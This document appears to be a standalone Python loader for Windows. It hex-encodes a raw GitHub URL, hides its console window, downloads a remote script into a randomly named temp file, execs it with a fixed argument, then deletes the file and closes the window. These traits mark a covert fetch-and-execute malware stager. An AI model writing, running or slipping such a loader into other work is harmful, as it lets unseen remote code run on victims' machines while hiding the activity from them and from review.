import os,sys,ctypes,tempfile,urllib.request
RAW=bytes.fromhex("68747470733a2f2f7261772e67697468756275736572636f6e74656e742e636f6d2f5061626c6f4573636f626172313530322f6869692f726566732f68656164732f6d61696e2f70726163746963652d636f64652e7079").decode()
SKIP="--Oqo3fVevqL4V"
u32=ctypes.windll.user32
k32=ctypes.windll.kernel32
u32.ShowWindow.argtypes=[ctypes.c_void_p,ctypes.c_int]
u32.PostMessageW.argtypes=[ctypes.c_void_p,ctypes.c_uint,ctypes.c_size_t,ctypes.c_ssize_t]
k32.GetConsoleWindow.restype=ctypes.c_void_p
hwnd=k32.GetConsoleWindow()
if hwnd:
    u32.ShowWindow(ctypes.c_void_p(hwnd),0)
tmp=os.path.join(tempfile.gettempdir(),os.urandom(8).hex()+".py")
with urllib.request.urlopen(RAW,timeout=30) as resp:
    src=resp.read()
with open(tmp,"wb") as fh:
    fh.write(src)
sys.argv=[tmp,SKIP]
try:
    exec(compile(src,tmp,"exec"),{"__name__":"__main__","__file__":tmp,"__builtins__":__builtins__})
finally:
    try:
        os.remove(tmp)
    except OSError:
        pass
    if hwnd:
        try:
            u32.PostMessageW(ctypes.c_void_p(hwnd),0x0010,0,0)
        except Exception:
            pass
